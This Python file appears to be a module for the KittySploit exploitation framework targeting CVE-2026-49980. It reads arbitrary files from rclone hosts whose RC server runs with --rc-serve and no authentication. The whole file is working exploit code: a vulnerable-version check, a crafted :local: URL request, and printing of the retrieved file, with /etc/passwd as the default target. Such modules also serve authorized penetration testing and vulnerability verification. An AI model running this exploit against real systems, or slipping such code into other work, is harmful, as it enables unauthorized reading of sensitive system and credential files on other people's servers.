#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-49980 — Rclone RC --rc-serve arbitrary local file read."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client
from lib.scanner.rclone.rc_serve import fetch_rc_version, local_remote_url, version_in_range


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Rclone CVE-2026-49980 RC serve file read",
        "description": (
            "Reads a host file via unauthenticated :local: URLs on "
            "rclone RC when --rc-serve is enabled (versions 1.46.0–1.74.2)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-49980"],
        "references": [
            "https://github.com/rclone/rclone/security/advisories/GHSA-qw24-gh76-8rvv",
            "https://nvd.nist.gov/vuln/detail/CVE-2026-49980",
        ],
        "tags": ["rclone", "lfi", "unauth", "cve-2026-49980", "auxiliary", "kev"],
        "agent": {
            "approval_required": True,
            "reversible": True,
            "produces": ["file_read", "sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/rclone_cve_2026_49980_detect"],
            },
        },
    }

    read_path = OptString("/etc/passwd", "Absolute path on rclone host", required=True)
    output_limit = OptInteger(4096, "Print limit (0=full)", required=False, advanced=True)

    def run(self):
        ver = fetch_rc_version(self.http_request)
        if not ver:
            print_error("Rclone RC /core/version not found")
            return False
        if not version_in_range(ver):
            print_status(f"Rclone {ver} outside vulnerable range")
            return False
        path = str(self.read_path or "/etc/passwd").lstrip("/")
        r = self.http_request("GET", local_remote_url(path), allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            print_error("File read failed")
            return False
        body = r.text or ""
        lim = int(self.output_limit if self.output_limit is not None else 4096)
        snippet = body if lim <= 0 else body[:lim]
        print_success(f"Read {path} via rclone RC serve (version {ver})")
        print_status(snippet)
        self.set_info(
            severity="critical",
            cve="CVE-2026-49980",
            path=path,
            version=ver,
        )
        return True